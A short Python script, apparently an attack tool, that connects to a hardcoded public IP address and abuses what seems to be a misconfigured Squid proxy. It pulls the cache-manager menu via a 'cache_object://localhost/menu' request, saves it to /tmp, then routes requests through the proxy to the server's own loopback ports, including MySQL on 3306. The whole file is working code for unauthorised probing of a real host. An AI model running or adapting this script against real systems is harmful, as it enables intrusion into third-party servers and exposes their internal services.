import socket, time
from concurrent.futures import ThreadPoolExecutor

IP0 = '52.49.32.208'

def req(data, timeout=10, maxread=8000):
    t0 = time.time()
    try:
        s = socket.create_connection((IP0, 80), timeout=4)
        s.settimeout(timeout)
        s.sendall(data)
        d = b''
        while True:
            try:
                x = s.recv(65536)
            except socket.timeout:
                d += b'<TIMEOUT>'
                break
            if not x: break
            d += x
            if len(d) > maxread: break
        s.close()
        return d, time.time() - t0
    except Exception as e:
        return ('ERR %s %s' % (type(e).__name__, str(e)[:50])).encode(), time.time() - t0

# full menu
d, dt = req(b'GET cache_object://localhost/menu HTTP/1.1\r\nHost: localhost\r\n\r\n', 15)
body = d.split(b'\r\n\r\n', 1)[1] if b'\r\n\r\n' in d else d
open('/tmp/menu.txt', 'wb').write(body)
print('MENU', len(body))
print(body.decode('utf8', 'replace').replace('\r', ''))

def get(u, host):
    return ('GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n' % (u, host)).encode()

tests = [
    ('127:9', get('http://127.0.0.1:9/', '127.0.0.1'), 8),
    ('127:3306', get('http://127.0.0.1:3306/', '127.0.0.1'), 8),
    ('example', get('http://example.com/', 'example.com'), 25),
]
out = [None] * len(tests)
with ThreadPoolExecutor(max_workers=4) as ex:
    futs = [ex.submit(req, data, to) for _, data, to in tests]
    for i, fu in enumerate(futs):
        out[i] = fu.result(timeout=40)
for (name, _, _), (d, dt) in zip(tests, out):
    print(name, '=>', d[:220].decode('latin1', 'replace').replace('\r', '|').replace('\n', '|'), '%.1fs' % dt)
print('DONE')
